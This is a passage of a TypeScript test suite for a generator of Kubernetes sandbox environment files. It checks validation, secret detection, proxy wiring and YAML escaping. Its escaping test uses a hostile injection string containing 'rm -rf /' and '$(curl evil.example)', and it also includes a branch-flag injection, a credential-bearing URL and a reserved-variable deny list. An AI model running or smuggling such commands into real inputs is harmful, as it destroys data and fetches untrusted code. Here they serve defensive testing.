import { describe, expect, it } from "vitest";
import { parseAllDocuments } from "yaml";
import { createHash } from "node:crypto";
import {
  ENVIRONMENT_LABEL,
  FINGERPRINT_ANNOTATION,
  GENERATOR_VERSION,
  GenerationRefused,
  generateEnvironmentFiles,
  generatedObjects,
  literalEnvValue,
  settingsFingerprint,
} from "./generate.js";
import { parseSandboxEnvironmentPlatform } from "./platform.js";
import { environmentNames, parseEnvironmentSettings, profileFromSettings, type RepoVisibility } from "./settings.js";
import { tarArchive } from "./tar.js";
import { TEST_CLAW_ORG, TEST_CLUSTER, TEST_LISTS, TEST_PLATFORM_FILE, TEST_VISIBILITY, testSettings } from "./test-fixtures.js";

type Json = Record<string, any>;

const generate = (overrides = {}, visibility: RepoVisibility = TEST_VISIBILITY) =>
  generateEnvironmentFiles({ settings: testSettings(overrides), lists: TEST_LISTS, cluster: TEST_CLUSTER, visibility, requestId: "req-1" });

/** Settings whose main repository is public on GitHub (TEST_VISIBILITY), so it is on the disk and extra build commands run in it. */
const PUBLIC_MAIN = { repos: [{ url: "https://github.com/acme-org/shared-lib.git", branch: "main", access: "r" as const }] };

const objectOf = (set: ReturnType<typeof generate>, kind: string): Json => {
  const found = generatedObjects(set).filter((entry) => entry.object["kind"] === kind);
  expect(found).toHaveLength(1);
  return found[0]!.object;
};

/** The two pods of a set: the sandbox's, as its template has it, and the builder's. */
const podTemplates = (set: ReturnType<typeof generate>): { sandbox: Json; builder: Json } => ({
  sandbox: objectOf(set, "SandboxTemplate").spec.podTemplate,
  builder: objectOf(set, "Job").spec.template,
});
const valuesOf = (container: Json, name: RegExp): Json => Object.fromEntries(container.env.filter((entry: Json) => name.test(entry.name)).map((entry: Json) => [entry.name, entry.value]));
const linesOf = (set: ReturnType<typeof generate>, file: string): string | undefined => set.files.find((entry) => entry.path === `acme-web/${file}`)?.content;

/** Every place an object names a Secret. */
function secretRefs(value: unknown, path = ""): string[] {
  if (Array.isArray(value)) return value.flatMap((item, index) => secretRefs(item, `${path}[${index}]`));
  if (!value || typeof value !== "object") return [];
  return Object.entries(value as Json).flatMap(([key, child]) =>
    /^(secret|secretRef|secretKeyRef|secretName|imagePullSecrets)$/.test(key) ? [`${path}.${key}`] : secretRefs(child, `${path}.${key}`),
  );
}

describe("the platform file", () => {
  it("offers the form with lists alone, and says which cluster values are missing", () => {
    const platform = parseSandboxEnvironmentPlatform({ lists: TEST_PLATFORM_FILE.lists, cluster: null });
    expect(platform.lists).not.toBeNull();
    expect(platform.cluster).toBeNull();
    expect(platform.clusterProblems.length).toBeGreaterThan(0);
  });

  it("refuses an image named by a tag, and a host the gateway does not name as a DNS name", () => {
    const cluster = structuredClone(TEST_PLATFORM_FILE.cluster) as Json;
    cluster.images.golden = "registry.example.net/workspace:latest";
    cluster.gatewayGitHosts = ["GitHub.com"];
    const problems = parseSandboxEnvironmentPlatform({ lists: TEST_PLATFORM_FILE.lists, cluster }).clusterProblems.join("\n");
    expect(problems).toContain("cluster.images.golden");
    expect(problems).toContain("by digest");
    expect(problems).toContain("cluster.gatewayGitHosts.0");
  });

  it("refuses a form image that has no digest in the cluster part", () => {
    const lists = structuredClone(TEST_PLATFORM_FILE.lists) as Json;
    lists.images.other = { label: "Other" };
    const platform = parseSandboxEnvironmentPlatform({ lists, cluster: TEST_PLATFORM_FILE.cluster });
    expect(platform.cluster).toBeNull();
    expect(platform.clusterProblems).toEqual(["cluster.images.other: the form offers this image but it is not named here"]);
  });
});

describe("request settings", () => {
  const problemsOf = (overrides: Json): string[] => {
    const result = parseEnvironmentSettings({ ...testSettings(), ...overrides }, TEST_LISTS, TEST_CLUSTER);
    return result.ok ? [] : result.problems;
  };

  it("accepts a complete request", () => {
    expect(parseEnvironmentSettings(testSettings(), TEST_LISTS, TEST_CLUSTER)).toEqual({ ok: true, settings: testSettings() });
  });

  it("refuses a field that is not part of a request", () => {
    expect(problemsOf({ namespace: "kube-system" }).join()).toContain("Unrecognized key");
    expect(problemsOf({ serviceAccountName: "admin" }).length).toBeGreaterThan(0);
  });

  it.each(["Acme", "acme_web", "-acme", "acme-", "1acme", "a".repeat(41), "acme/../x"])("refuses the name %s", (name) => {
    expect(problemsOf({ name })[0]).toContain("name:");
  });

  it("refuses values that are not on the platform's lists", () => {
    expect(problemsOf({ image: "ubuntu:latest", diskSize: "900Gi", resources: "huge", warmCount: 9 })).toEqual([
      "image: not on the list of base images",
      "diskSize: not on the list of disk sizes",
      "resources: not on the list of CPU and memory sizes",
      "warmCount: must be between 0 and 2",
    ]);
  });

  it("refuses a repository address with a login, and never repeats the address", () => {
    const problems = problemsOf({ repos: [{ url: "https://someone:hunter2token@github.com/acme-org/app.git", branch: "main", access: "r" }] });
    expect(problems).toHaveLength(1);
    expect(problems[0]).toContain("repos.0.url: carries a login");
    expect(problems[0]).not.toContain("hunter2token");
  });

  it("refuses two repositories in one folder, a repeated repository and a bad branch", () => {
    expect(problemsOf({ repos: [{ url: "https://github.com/a/web.git", branch: "main", access: "r" }, { url: "https://github.com/b/web.git", branch: "main", access: "r" }] })).toEqual([
      "repos.1.folder: two repositories cannot share a folder",
    ]);
    expect(problemsOf({ repos: [{ url: "https://github.com/a/web.git", branch: "main", access: "r" }, { url: "https://github.com/a/web", branch: "dev", folder: "again", access: "r" }] })).toEqual([
      "repos.1.url: this repository is listed twice",
    ]);
    expect(problemsOf({ repos: [{ url: "https://github.com/a/web.git", branch: "main..dev", access: "r" }] })).toEqual(["repos.0.branch: must be a branch name"]);
    expect(problemsOf({ repos: [{ url: "https://github.com/a/web.git", branch: "-b evil", access: "r" }] })[0]).toContain("repos.0.branch");
  });

  it("refuses a variable that would re-point the platform's wiring", () => {
    for (const name of ["HTTPS_PROXY", "NO_PROXY", "NPM_CONFIG_REGISTRY", "GIT_CONFIG_COUNT", "NIX_CONFIG", "LD_PRELOAD", "PATH", "WORKSPACE_TEMPLATE"]) {
      expect(problemsOf({ env: [{ name, value: "x" }] })).toEqual([`env.${name}: this name is kept for the platform`]);
    }
    expect(problemsOf({ env: [{ name: "https_proxy", value: "x" }] })[0]).toContain("env.0.name");
  });

  it("refuses a variable that looks like a secret, without repeating its value", () => {
    const byName = problemsOf({ env: [{ name: "NPM_TOKEN", value: "plainvalue123" }] });
    expect(byName).toEqual(["env.NPM_TOKEN: looks like a secret; a plain variable is visible to everything in the sandbox"]);
    const byValue = problemsOf({ env: [{ name: "REGISTRY", value: "ghp_abcdefghijklmnopqrstuvwxyz0123" }] });
    expect(byValue[0]).toContain("env.REGISTRY: looks like a secret");
    expect(byValue.join()).not.toContain("ghp_");
    expect(problemsOf({ env: [{ name: "DB", value: "postgres://app:pw12345@db.example.com/app" }] })[0]).toContain("looks like a secret");
  });

  it("refuses the workspace server's port, a low port and a port named twice", () => {
    expect(problemsOf({ ports: { ws: 8888 } })[0]).toContain("always open");
    expect(problemsOf({ ports: { ssh: 22 } })[0]).toContain("ports.ssh");
    expect(problemsOf({ ports: { a: 3000, b: 3000 } })).toEqual(["ports.b: this port is named twice"]);
  });

  it("writes the profile a run reads, on the environment's own template", () => {
    expect(profileFromSettings(testSettings())).toEqual({
      slug: "sandbox-acme-web-setup",
      name: "Acme web",
      description: "The Acme web app and its shared library.",
      repoUrl: "ssh://git@ssh.git.example.net/acme/web.git",
      defaultBranch: "main",
      cloneDepth: 1,
      workDir: "/workspace/web",
      template: "acme-web-workspace-template",
      steps: [{ type: "run", label: "migrate", cmd: "npm run migrate" }],
      ports: { web: 3000, api: 4000 },
      auxRepos: [{ name: "shared", url: "https://github.com/acme-org/shared-lib.git", defaultBranch: "release/1.x", workDir: "/workspace/shared" }],
    });
  });

  it("keeps every derived name inside a Kubernetes name", () => {
    for (const name of Object.values(environmentNames(`a${"b".repeat(39)}`))) expect(name.length).toBeLessThanOrEqual(63);
  });

  it("takes one of two networks and nothing else: no site, no port, no class, and never one left out", () => {
    expect(problemsOf({ network: "package-sites" })).toEqual([]);
    expect(problemsOf({ network: "none" })).toEqual([]);
    for (const network of ["bake", "ws", "", null, undefined, 3134, ["package-sites"], { packageManagers: true, domains: ["example.com"] }]) {
      expect(problemsOf({ network }).join(), JSON.stringify(network)).toContain("network:");
    }
    expect(problemsOf({ internet: { packageManagers: true, domains: [] } }).join()).toContain("Unrecognized key");
    expect(problemsOf({ proxyPort: 3134 }).join()).toContain("Unrecognized key");
  });
});

describe("generated files", () => {
  it("gives the full set: one object per file, in the units of the deploy repo", () => {
    expect(generate().files.map((file) => file.path)).toEqual([
      "acme-web/apply-notes.md",
      "acme-web/k8s/bake/sandboxes/PersistentVolumeClaim.acme-web-golden-pvc.yaml",
      "acme-web/k8s/bake/sandboxes/Job.acme-web-golden-builder.yaml",
      "acme-web/k8s/golden/sandboxes/VolumeSnapshot.acme-web-golden-snap-v1.yaml",
      "acme-web/k8s/golden/sandboxes/ConfigMap.prebake-acme-web.yaml",
      "acme-web/k8s/golden/sandboxes/SandboxTemplate.acme-web-workspace-template.yaml",
      "acme-web/k8s/golden/sandboxes/SandboxWarmPool.acme-web-warmpool.yaml",
    ]);
  });

  it("uses the cluster's own classes, as the hand-written files do: ws or git for a sandbox by the request's one choice, bake for every builder", () => {
    const inside = "localhost,127.0.0.1,::1,.svc,.svc.cluster.local,.cluster.local";
    const pointedAt = (port: number, direct: string): Json => {
      const url = `http://192.0.2.12:${port}`;
      return { HTTP_PROXY: url, HTTPS_PROXY: url, http_proxy: url, https_proxy: url, NO_PROXY: direct, no_proxy: direct };
    };
    for (const [network, egress, port, direct] of [
      // kata-workspace-template
      ["package-sites", "ws", 3130, `${inside},{name:git_gateway}`],
      // sbx-git-template
      ["none", "git", 3131, `${inside},169.254.169.254,{name:git_gateway}`],
    ] as const) {
      const { sandbox, builder } = podTemplates(generate({ network }));
      expect(sandbox.metadata.labels["example.com/egress"]).toBe(egress);
      expect(valuesOf(sandbox.spec.containers[0], /_proxy$/i)).toEqual(pointedAt(port, direct));
      // Job.xyne-spaces-golden-builder.yaml, whatever the request says
      expect(builder.metadata.labels["example.com/egress"]).toBe("bake");
      expect(valuesOf(builder.spec.containers[0], /_proxy$/i)).toEqual(pointedAt(3134, `${inside},169.254.169.254`));
      expect(valuesOf(builder.spec.initContainers[0], /_proxy$/i)).toEqual({ BUILD_GIT_PROXY: "192.0.2.12:3134" });
    }
  });

  it("holds no network rule, opens no port of the gatekeeper and lists no site", () => {
    for (const network of ["package-sites", "none"] as const) {
      const set = generate({ network });
      expect(generatedObjects(set).map(({ object }) => object["kind"])).not.toContain("NetworkPolicy");
      for (const file of set.files.filter((entry) => entry.path.endsWith(".yaml"))) {
        // none of these words anywhere, and no line that ends with "egress:"
        expect(file.content, file.path).not.toMatch(/http_port|dstdomain|http_access|podSelector|ingress:/);
        expect(file.content, file.path).not.toMatch(/egress:$/m);
        // the only ports of the gatekeeper that are named are the two classes' own
        const named = new Set([...file.content.matchAll(/192\.0\.2\.12:(\d+)/g)].map((match) => match[1]!));
        expect([...named].filter((port) => ![network === "none" ? "3131" : "3130", "3134"].includes(port)), file.path).toEqual([]);
      }
    }
  });

  it("gives the same bytes for the same settings, and another fingerprint for another setting or another disk", () => {
    expect(generate()).toEqual(generate());
    expect(generate({ warmCount: 2 }).fingerprint).not.toBe(generate().fingerprint);
    expect(generate({ network: "none" }).fingerprint).not.toBe(generate().fingerprint);
    // the same settings, with the shared library private now: it leaves the disk, so the files are others
    expect(generate({}, new Map([["github.com/acme-org/shared-lib", "private"]])).fingerprint).not.toBe(generate().fingerprint);
    // an answer about a repository that is not in the request changes nothing
    expect(generate({}, new Map([...TEST_VISIBILITY, ["github.com/acme-org/other", "public"]]))).toEqual(generate());
  });

  it("puts the generator's version in the fingerprint", () => {
    const input = { settings: testSettings(), lists: TEST_LISTS, cluster: TEST_CLUSTER, visibility: TEST_VISIBILITY };
    // the same value as the generator's, keys in order and nothing left out
    const sorted = (value: unknown): unknown =>
      Array.isArray(value)
        ? value.map(sorted)
        : value && typeof value === "object"
          ? Object.fromEntries(Object.entries(value).filter(([, v]) => v !== undefined).sort(([a], [b]) => (a < b ? -1 : a > b ? 1 : 0)).map(([k, v]) => [k, sorted(v)]))
          : value;
    const fingerprint = (version: number): string => {
      const text = JSON.stringify(sorted({ v: version, settings: input.settings, lists: input.lists, cluster: input.cluster, onDisk: ["github.com/acme-org/shared-lib"] }));
      return createHash("sha256").update(text, "utf8").digest("hex");
    };
    expect(GENERATOR_VERSION).toBe(7);
    expect(settingsFingerprint(input)).toBe(fingerprint(GENERATOR_VERSION));
    expect(fingerprint(GENERATOR_VERSION - 1)).not.toBe(settingsFingerprint(input));
  });

  it("writes one object per file, each in the fixed namespace with the fingerprint and the environment label", () => {
    const set = generate();
    for (const file of set.files.filter((entry) => entry.path.endsWith(".yaml"))) {
      const docs = parseAllDocuments(file.content);
      expect(docs).toHaveLength(1);
      const object = docs[0]!.toJS() as Json;
      expect(object.metadata.namespace).toBe("sandboxes");
      expect(object.metadata.annotations[FINGERPRINT_ANNOTATION]).toBe(set.fingerprint);
      expect(object.metadata.labels[ENVIRONMENT_LABEL]).toBe("acme-web");
      expect(file.content).toContain(`# Settings fingerprint: ${set.fingerprint}`);
    }
  });

  it("builds a template with no Secret, no cluster token, no DNS and only the named ports", () => {
    const template = objectOf(generate(), "SandboxTemplate");
    const pod = template.spec.podTemplate.spec;
    expect(secretRefs(template)).toEqual([]);
    expect(pod.automountServiceAccountToken).toBe(false);
    expect(pod.enableServiceLinks).toBe(false);
    expect(pod.serviceAccountName).toBeUndefined();
    expect(pod.hostNetwork).toBeUndefined();
    expect(pod.dnsPolicy).toBe("None");
    expect(pod.dnsConfig).toEqual({ nameservers: ["127.0.0.1"] });
    expect(pod.hostAliases).toEqual([{ ip: "127.0.0.1", hostnames: ["localhost"] }]);
    expect(pod.runtimeClassName).toBe("sandbox-vm");
    expect(pod.nodeSelector).toEqual({ "example.com/pool": "{name:sandbox_pool}" });
    expect(pod.tolerations).toEqual([{ key: "workload", value: "sandboxes", effect: "NoSchedule" }]);
    expect(template.spec.networkPolicyManagement).toBe("Unmanaged");
    expect(template.spec.envVarsInjectionPolicy).toBe("Disallowed");
    expect(template.spec.podTemplate.metadata.labels).toEqual({ [ENVIRONMENT_LABEL]: "acme-web", "example.com/egress": "ws" });
    const container = pod.containers[0];
    expect(container.ports).toEqual([{ containerPort: 8888 }, { containerPort: 3000 }, { containerPort: 4000 }]);
    expect(container.image).toBe(TEST_CLUSTER.images["golden"]);
    expect(container.securityContext).toMatchObject({ runAsNonRoot: true, privileged: false, allowPrivilegeEscalation: false, capabilities: { drop: ["ALL"] } });
    expect(container.resources).toEqual(TEST_LISTS.resourceSizes["standard"]!.sandbox);
    expect(pod.volumes.map((volume: Json) => volume.configMap?.name)).toEqual(["prebake-acme-web", "git-gateway-ca"]);
  });

  it("sends every address form of every git host to the gateway, over HTTPS and under its own CA", () => {
    const env: Json[] = objectOf(generate(), "SandboxTemplate").spec.podTemplate.spec.containers[0].env;
    const git = Object.fromEntries(env.filter((entry) => entry.name.startsWith("GIT_")).map((entry) => [entry.name, entry.value]));
    expect(git["GIT_SSL_CAINFO"]).toBe("/etc/git-gateway-ca/ca.crt");
    expect(git["GIT_CONFIG_COUNT"]).toBe("5");
    expect(Object.keys(git)).toHaveLength(12);
    const rewrites = [0, 1, 2, 3, 4].map((index) => [git[`GIT_CONFIG_VALUE_${index}`], git[`GIT_CONFIG_KEY_${index}`]]);
    expect(rewrites).toEqual([
      // a Bitbucket server: its own ssh name, and "/scm/" in front of the project over HTTPS
      ...["ssh://git@ssh.git.example.net/", "https://git.example.net/scm/"].map((from) => [from, "url.https://{name:git_gateway}/git.example.net/.insteadOf"]),
      ...["git@github.com:", "https://github.com/", "ssh://git@github.com/"].map((from) => [from, "url.https://{name:git_gateway}/github.com/.insteadOf"]),
    ]);
  });

  it("puts the platform's variables after a person's, so none can be replaced", () => {
    const env: Json[] = objectOf(generate(), "SandboxTemplate").spec.podTemplate.spec.containers[0].env;
    const names = env.map((entry) => entry.name);
    expect(names.indexOf("APP_MODE")).toBeLessThan(names.indexOf("WORKSPACE_TEMPLATE"));
    expect(names.indexOf("APP_MODE")).toBeLessThan(names.indexOf("HTTPS_PROXY"));
    expect(env.find((entry) => entry.name === "HTTPS_PROXY")!.value).toBe("http://192.0.2.12:3130");
    expect(env.find((entry) => entry.name === "NPM_CONFIG_REGISTRY")!.value).toBe("https://registry.npmjs.org/");
    const nix = env.find((entry) => entry.name === "NIX_CONFIG")!.value as string;
    expect(nix).toContain("require-sigs = true");
    expect(nix).toContain("accept-flake-config = false");
  });

  it("takes the snapshot's name from one place", () => {
    const set = generate();
    const snapshot = objectOf(set, "VolumeSnapshot");
    expect(snapshot.metadata.name).toBe("acme-web-golden-snap-v1");
    expect(snapshot.spec.source.persistentVolumeClaimName).toBe(objectOf(set, "PersistentVolumeClaim").metadata.name);
    expect(objectOf(set, "SandboxTemplate").spec.volumeClaimTemplates[0].spec.dataSource.name).toBe("acme-web-golden-snap-v1");
    expect(objectOf(set, "SandboxWarmPool").spec).toEqual({ replicas: 1, sandboxTemplateRef: { name: "acme-web-workspace-template" } });
  });

  it("names no Secret and holds no key: the clone step has the disk and a memory folder, the build step the disk and nothing more", () => {
    const set = generate();
    const job = objectOf(set, "Job");
    const pod = job.spec.template.spec;
    expect(generatedObjects(set).flatMap(({ object }) => secretRefs(object))).toEqual([]);
    expect(generatedObjects(set).map(({ object }) => object["kind"])).not.toContain("Secret");
    expect(pod.volumes).toEqual([
      { name: "workspace", persistentVolumeClaim: { claimName: "acme-web-golden-pvc" } },
      { name: "clone-home", emptyDir: { medium: "Memory", sizeLimit: "16Mi" } },
    ]);
    const clone = pod.initContainers[0];
    const build = pod.containers[0];
    expect(clone.volumeMounts).toEqual([
      { name: "workspace", mountPath: "/home/nixuser/workspace" },
      { name: "clone-home", mountPath: "/tmp/clone-home" },
    ]);
    expect(clone.env.map((entry: Json) => entry.name)).toEqual(["BUILD_REPOS", "BUILD_GIT_PROXY"]);
    expect(pod.initContainers).toHaveLength(1);
    expect(pod.containers).toHaveLength(1);
    expect(build.volumeMounts).toEqual([{ name: "workspace", mountPath: "/home/nixuser/workspace" }]);
    // no name that starts with GIT_ or SSH_, and none with KEY or SECRET anywhere in it
    expect(build.env.filter((entry: Json) => /^(?:GIT|SSH)_/.test(entry.name) || /KEY|SECRET/.test(entry.name))).toEqual([]);
    expect(build.command[2]).not.toMatch(/git-keys|clone-home|GIT_SSH/);
    expect(pod.automountServiceAccountToken).toBe(false);
    expect(pod.enableServiceLinks).toBe(false);
    expect(job.spec.activeDeadlineSeconds).toBe(7200);
    // a finished Job that removed itself would be made, and run, again by the next apply of the deploy repo
    expect(job.spec.ttlSecondsAfterFinished).toBeUndefined();
    expect(job.metadata.annotations).toEqual({ [FINGERPRINT_ANNOTATION]: set.fingerprint, "xyne.ai/environment-request": "req-1" });
    expect(job.spec.template.metadata.labels).toEqual({ [ENVIRONMENT_LABEL]: "acme-web", "app.kubernetes.io/component": "golden-builder", "example.com/egress": "bake" });
    expect(build.securityContext.runAsNonRoot).toBe(true);
    expect(clone.securityContext.runAsNonRoot).toBe(true);
    // no DNS and no address of a git host: git hands the proxy a name, and the proxy looks it up
    expect(pod.dnsPolicy).toBe("None");
    expect(pod.dnsConfig).toEqual({ nameservers: ["127.0.0.1"] });
    expect(pod.hostAliases).toBeUndefined();
  });

  it("clones only the public GitHub repositories, over HTTPS with no login, and leaves the request's own address on the disk", () => {
    const set = generate();
    const pod = objectOf(set, "Job").spec.template.spec;
    const cloneEnv = Object.fromEntries(pod.initContainers[0].env.map((entry: Json) => [entry.name, entry.value]));
    // the main repository is on a Bitbucket server: off the disk
    expect(cloneEnv["BUILD_REPOS"]).toBe("shared|release/1.x|https://github.com/acme-org/shared-lib.git|https://github.com/acme-org/shared-lib.git");
    expect(cloneEnv["BUILD_GIT_PROXY"]).toBe("192.0.2.12:3134");
    const buildEnv = Object.fromEntries(pod.containers[0].env.map((entry: Json) => [entry.name, entry.value]));
    expect(buildEnv["BUILD_FOLDERS"]).toBe("shared");
    expect(buildEnv["BUILD_MAIN_FOLDER"]).toBe("web");
    const script: string = pod.initContainers[0].command[2];
    for (const setting of ["credential.helper=", "protocol.allow=never", "protocol.https.allow=always", "http.followRedirects=false", "core.hooksPath=/dev/null", "core.fsmonitor=false"]) {
      expect(script).toContain(`-c ${setting}`);
    }
    expect(script).not.toMatch(/ssh|acme/i);
    expect(set.offDisk).toEqual([{ repo: "git.example.net/acme/web", folder: "web", reason: "not-github" }]);
  });

  it("clones a repository typed in another form from GitHub's own address, and keeps the typed one as the disk's origin", () => {
    const set = generate({ repos: [{ url: "git@github.com:Acme-Org/Shared-Lib.git", branch: "main", access: "r" }] }, new Map([["github.com/acme-org/shared-lib", "public"]]));
    const cloneEnv = Object.fromEntries(objectOf(set, "Job").spec.template.spec.initContainers[0].env.map((entry: Json) => [entry.name, entry.value]));
    expect(cloneEnv["BUILD_REPOS"]).toBe("shared-lib|main|https://github.com/acme-org/shared-lib.git|git@github.com:Acme-Org/Shared-Lib.git");
    expect(set.offDisk).toEqual([]);
  });

  it("leaves a private and a Bitbucket repository off the builder and the snapshot, says so in the notes, and is not refused for them", () => {
    const set = generate({}, new Map([["github.com/acme-org/shared-lib", "private"]]));
    const pod = objectOf(set, "Job").spec.template.spec;
    const cloneEnv = Object.fromEntries(pod.initContainers[0].env.map((entry: Json) => [entry.name, entry.value]));
    expect(cloneEnv["BUILD_REPOS"]).toBe("");
    expect(Object.fromEntries(pod.containers[0].env.map((entry: Json) => [entry.name, entry.value]))["BUILD_FOLDERS"]).toBe("");
    expect(set.offDisk).toEqual([
      { repo: "git.example.net/acme/web", folder: "web", reason: "not-github" },
      { repo: "github.com/acme-org/shared-lib", folder: "shared", reason: "private" },
    ]);
    // the snapshot is of the disk, which then holds no code; the profile still lists both, so each sandbox clones them
    expect(objectOf(set, "VolumeSnapshot").spec.source.persistentVolumeClaimName).toBe("acme-web-golden-pvc");
    const notes = linesOf(set, "apply-notes.md")!;
    expect(notes).toContain("Nothing: no repository of this environment is public on GitHub, so the disk holds no code.");
    expect(notes).toContain("- git.example.net/acme/web, in `web`: it is on git.example.net, not on GitHub");
    expect(notes).toContain("- github.com/acme-org/shared-lib, in `shared`: GitHub does not show it to somebody who is not signed in: it is private, or there is no repository of that name");
    // the git gateway refuses a mixed list (git-gateway visibility.ts): the notes say what such a list gets
    expect(notes).toContain(
      "When the list of repositories mixes public and private ones, the git gateway gives its sandboxes no git at all, so keep all of them public or all of them private.",
    );
    // nothing to say of the gateway when every repository is on the disk
    const allPublic = generate({ repos: [{ url: "https://github.com/acme-org/shared-lib.git", branch: "main", access: "r" }] }, new Map([["github.com/acme-org/shared-lib", "public"]]));
    expect(linesOf(allPublic, "apply-notes.md")).not.toContain("mixes public and private");
  });

  it("is made only once GitHub has said whether each repository is public", () => {
    const refusal = (() => {
      try {
        generate({}, new Map());
      } catch (err) {
        return err;
      }
    })();
    expect(refusal).toBeInstanceOf(GenerationRefused);
    expect((refusal as GenerationRefused).problems.join("\n")).toContain("GitHub did not say whether github.com/acme-org/shared-lib is public");
  });

  it("refuses an install step and extra build commands for a repository that is not on the disk", () => {
    const refused = (overrides: object, visibility?: RepoVisibility): string[] => {
      try {
        generate(overrides, visibility);
        return [];
      } catch (err) {
        if (err instanceof GenerationRefused) return err.problems;
        throw err;
      }
    };
    // the main repository (web) is on a Bitbucket server; a step's folders are under it
    expect(refused({ steps: [{ type: "install", packages: ["apps/site"] }] })).toEqual([
      "steps.0: installs packages in web, which is not on the disk (it is on git.example.net, not on GitHub). Packages are installed only for a repository on the disk; remove this step",
    ]);
    expect(refused({ steps: [{ type: "install", packages: ["../shared"], cmd: "npm i" }] }).join("\n")).toContain("steps.0: installs packages in web");
    expect(refused({ extraBuildCommands: "npm run build" })).toEqual([
      "extraBuildCommands: they run in the main repository, which is not on the disk (it is on git.example.net, not on GitHub). Remove them, or run the command in a boot step",
    ]);
    // a step for the public repository's folder is made, and refused once that one is private
    expect(refused({ steps: [{ type: "install", packages: ["../shared"] }] })).toEqual([]);
    expect(refused({ steps: [{ type: "install", packages: ["../shared"] }] }, new Map([["github.com/acme-org/shared-lib", "private"]]))).toEqual([
      "steps.0: installs packages in shared, which is not on the disk (GitHub does not show it to somebody who is not signed in: it is private, or there is no repository of that name). Packages are installed only for a repository on the disk; remove this step",
    ]);
  });

  it("keeps free text as a value: it cannot add a field, an object or a script line", () => {
    const hostile = 'echo hi\n---\napiVersion: v1\nkind: Secret\nmetadata: {name: x}\n"; rm -rf / #\n$(curl evil.example)';
    const set = generate({ ...PUBLIC_MAIN, extraBuildCommands: hostile, description: "a: b\n---\nkind: Secret", env: [{ name: "NOTE", value: "x\"\n  - name: HTTPS_PROXY" }] });
    expect(generatedObjects(set).map((entry) => entry.object["kind"])).toEqual([
      "PersistentVolumeClaim", "Job", "VolumeSnapshot", "ConfigMap", "SandboxTemplate", "SandboxWarmPool",
    ]);
    const build = objectOf(set, "Job").spec.template.spec.containers[0];
    expect(build.env.find((entry: Json) => entry.name === "EXTRA_BUILD_COMMANDS").value).toBe(literalEnvValue(hostile));
    expect(build.command[2]).toBe(objectOf(generate(), "Job").spec.template.spec.containers[0].command[2]);
    const env: Json[] = objectOf(set, "SandboxTemplate").spec.podTemplate.spec.containers[0].env;
    expect(env.filter((entry) => entry.name === "HTTPS_PROXY")).toHaveLength(1);
  });

  it("keeps words kubectl would read as true, false or a number as text", () => {
    const words = ["no", "yes", "on", "off", "y", "n", "1_000", "0x1f", "1:30", "null", "~", "010", "1e3", "2026-01-01"];
    const set = generate({
      name: "on",
      env: [...words.map((value, index) => ({ name: `WORD_${index}`, value })), { name: "N", value: "y" }],
      repos: [{ url: "https://github.com/acme-org/shared-lib.git", branch: "main", folder: "no", access: "r" }],
    });
    for (const file of set.files.filter((entry) => entry.path.endsWith(".yaml"))) {
      expect(parseAllDocuments(file.content, { version: "1.1" }).map((doc) => doc.toJS())).toEqual(parseAllDocuments(file.content).map((doc) => doc.toJS()));
    }
    const file = set.files.find((entry) => entry.path.endsWith("SandboxTemplate.on-workspace-template.yaml"))!;
    const template = parseAllDocuments(file.content, { version: "1.1" })[0]!.toJS() as Json;
    expect(template.metadata.labels[ENVIRONMENT_LABEL]).toBe("on");
    const env: Json[] = template.spec.podTemplate.spec.containers[0].env;
    expect(words.map((_, index) => env.find((entry) => entry.name === `WORD_${index}`)!.value)).toEqual(words);
    expect(env.find((entry) => entry.name === "N")!.value).toBe("y");
  });

  it("writes text with a tab or an accent on one quoted line: the deploy tool's reader refuses a block that starts with a tab", () => {
    const typed = "\tmake all\n\techo é ✓ 🙂\n  indented";
    const set = generate({ ...PUBLIC_MAIN, extraBuildCommands: typed });
    const build = objectOf(set, "Job").spec.template.spec.containers[0];
    expect(build.env.find((entry: Json) => entry.name === "EXTRA_BUILD_COMMANDS").value).toBe(typed);
    const job = set.files.find((file) => file.path.endsWith("Job.acme-web-golden-builder.yaml"))!.content;
    expect(job).toContain('value: "\\tmake all\\n\\techo é ✓ 🙂\\n  indented"\n');
    for (const file of set.files.filter((entry) => entry.path.endsWith(".yaml"))) expect(file.content).not.toContain("\t");
  });

  it.each(["0o17", "010", "0x1F", "1_000", "1e3", "12:30:45", "2026-01-01", "no", "on", "y", "~", "null", ".inf", "=", "<<"])("keeps the typed value %s as text", (value) => {
    const set = generate({ env: [{ name: "APP_MODE", value }] });
    const env = objectOf(set, "SandboxTemplate").spec.podTemplate.spec.containers[0].env;
    expect(env.find((entry: Json) => entry.name === "APP_MODE").value).toBe(value);
  });

  it("writes a value so that Kubernetes hands it over as typed", () => {
    // what Kubernetes does: "$$" is one "$", "$(NAME)" is filled in when NAME is set, anything else stays
    const kubernetes = (text: string, vars: Record<string, string>): string =>
      text.replace(/\$\$|\$\(([^)]*)\)/g, (all, name?: string) => (all === "$$" ? "$" : name !== undefined && name in vars ? vars[name]! : all));
    for (const typed of ["echo $$(id) $(APP_MODE)", "$$", "a$", "$$$", "$HOME $$HOME", "$(A)$$(B)", "${X}", "cost: 5$"]) {
      expect(kubernetes(literalEnvValue(typed), { APP_MODE: "development", A: "1", B: "2" })).toBe(typed);
    }
  });

  it("holds no placeholder but the platform's own, in the scripts too", () => {
    const found = new Set(generate().files.flatMap((file) => [...file.content.matchAll(/\{[a-z_]+(?::[a-z0-9_-]+)*\}/g)].map((match) => match[0])));
    expect([...found].sort()).toEqual(["{name:git_gateway}", "{name:sandbox_pool}"]);
  });

  it("writes notes that put the snapshot after the build, name every file once, and say where the git key is and who gets it", () => {
    const set = generate();
    const notes = linesOf(set, "apply-notes.md")!;
    for (const file of set.files.filter((entry) => entry.path.endsWith(".yaml"))) {
      expect(notes.split(`stacks/example/${file.path.slice("acme-web/".length)}`)).toHaveLength(2);
    }
    const at = (text: string): number => {
      expect(notes).toContain(text);
      return notes.indexOf(text);
    };
    expect(at("has finished, and read its log")).toBeLessThan(at("VolumeSnapshot.acme-web"));
    // every environment adds its own snapshot to the cluster's rule, by name: it is no step for the cluster's first one only
    expect(at("by its exact name and not as a pattern: `acme-web-golden-snap-v1`")).toBeGreaterThan(at("## Add and apply, in this order"));
    expect(notes).toContain("Without it this environment's sandboxes cannot start.");
    expect(notes).toContain("Nothing here opens a port, adds a network rule or lists a site.");
    expect(notes).toContain("- The sandboxes: `example.com/egress: ws`, port 3130 of the gatekeeper. They reach the package sites");
    expect(notes).toContain("- The builder: `example.com/egress: bake`, port 3134.");
    expect(notes).toContain("Ruby, Rust and Python packages");
    expect(linesOf(generate({ network: "none" }), "apply-notes.md")).toContain("- The sandboxes: `example.com/egress: git`, port 3131 of the gatekeeper, which lets nothing through.");
